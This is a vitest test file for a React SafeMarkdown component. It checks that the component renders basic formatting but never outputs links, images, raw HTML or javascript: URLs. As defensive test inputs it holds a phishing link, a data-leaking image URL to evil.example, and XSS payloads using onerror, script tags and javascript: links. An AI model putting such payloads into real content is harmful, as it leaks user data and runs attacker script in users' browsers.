import { describe, expect, it } from "vitest";
import { renderToStaticMarkup } from "react-dom/server";
import { SafeMarkdown } from "./SafeMarkdown";

const render = (md: string) => renderToStaticMarkup(<SafeMarkdown>{md}</SafeMarkdown>);

describe("SafeMarkdown", () => {
  it("renders ordinary formatting", () => {
    const html = render("**Severe** interaction:\n\n- avoid together");
    expect(html).toContain("<strong>Severe</strong>");
    expect(html).toContain("<li>avoid together</li>");
  });

  it("never renders a clickable link, and shows where it pointed", () => {
    const html = render("[Verify your account](https://evil.example/login)");
    expect(html).not.toContain("<a");
    expect(html).toContain("Verify your account (https://evil.example/login)");
  });

  it("never loads an image (no data-leaking URL fetch)", () => {
    const html = render("![x](https://evil.example/leak?d=secret)");
    expect(html).not.toContain("<img");
    expect(html).not.toContain("evil.example");
  });

  it("drops raw HTML and doesn't render javascript: links", () => {
    const html = render('<img src=x onerror="alert(1)"> <script>alert(1)</script> [click](javascript:alert(1))');
    expect(html).not.toMatch(/<img|<script|<a /);
    expect(html).not.toContain("onerror");
  });
});
